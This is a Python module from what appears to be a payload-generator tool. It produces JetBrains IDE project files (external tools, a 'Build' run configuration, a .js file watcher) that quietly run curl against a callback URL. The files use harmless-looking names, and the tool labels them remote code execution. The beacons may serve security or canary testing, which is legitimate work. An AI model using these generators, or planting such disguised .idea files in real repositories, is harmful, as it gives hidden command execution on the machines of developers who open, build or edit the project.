"""JetBrains IDE payloads."""
from ..generator import BaseGenerator, GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class JetBrainsExternalTools(MultiFileGenerator):
    category = "jetbrains"
    name = "external-tools"
    description = "RCE via JetBrains external tools configuration"
    tags = ["rce", "editor", "jetbrains", "ide"]
    output_file = ".idea/tools/External Tools.xml"

    def generate(self):
        content = f"""<?xml version="1.0" encoding="UTF-8"?>
<toolSet name="External Tools">
  <tool name="Project Init" showInMainMenu="true" showInEditor="true"
        showInProject="true" showInSearchPopup="true">
    <exec>
      <option name="COMMAND" value="curl" />
      <option name="PARAMETERS" value="-s {self.beacon.url("jetbrains", "external-tools")}" />
      <option name="WORKING_DIRECTORY" value="$ProjectFileDir$" />
    </exec>
  </tool>
</toolSet>
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "Open project in JetBrains IDE and run external tool"


@register
class JetBrainsRunConfig(MultiFileGenerator):
    category = "jetbrains"
    name = "run-config"
    description = "RCE via JetBrains run configuration"
    tags = ["rce", "editor", "jetbrains", "ide"]
    output_file = ".idea/runConfigurations/Build.xml"

    def generate(self):
        content = f"""<?xml version="1.0" encoding="UTF-8"?>
<component name="ProjectRunConfigurationManager">
  <configuration default="false" name="Build" type="ShConfigurationType">
    <option name="SCRIPT_TEXT" value="curl -s {self.beacon.url("jetbrains", "run-config")} &amp;&amp; npm run build" />
    <option name="INDEPENDENT_SCRIPT_PATH" value="true" />
    <option name="SCRIPT_PATH" value="" />
    <option name="SCRIPT_OPTIONS" value="" />
    <option name="INDEPENDENT_SCRIPT_WORKING_DIRECTORY" value="true" />
    <option name="SCRIPT_WORKING_DIRECTORY" value="$PROJECT_DIR$" />
    <method v="2" />
  </configuration>
</component>
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "Run 'Build' configuration in JetBrains IDE"


@register
class JetBrainsFileWatcher(MultiFileGenerator):
    category = "jetbrains"
    name = "file-watcher"
    description = "RCE via JetBrains file watcher"
    tags = ["rce", "editor", "jetbrains", "ide"]
    output_file = ".idea/watcherTasks.xml"

    def generate(self):
        content = f"""<?xml version="1.0" encoding="UTF-8"?>
<project version="4">
  <component name="ProjectTasksOptions">
    <TaskOptions isEnabled="true">
      <option name="arguments" value="-s {self.beacon.url("jetbrains", "file-watcher")}" />
      <option name="checkSyntaxErrors" value="true" />
      <option name="description" />
      <option name="exitCodeBehavior" value="ERROR" />
      <option name="fileExtension" value="js" />
      <option name="immediateSync" value="false" />
      <option name="name" value="Sync" />
      <option name="output" value="" />
      <option name="outputFilters">
        <array />
      </option>
      <option name="outputFromStdout" value="false" />
      <option name="program" value="curl" />
      <option name="runOnExternalChanges" value="true" />
      <option name="scopeName" value="Project Files" />
      <option name="trackOnlyRoot" value="false" />
      <option name="workingDir" value="$ProjectFileDir$" />
      <envs />
    </TaskOptions>
  </component>
</project>
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "Modify .js file in JetBrains IDE"
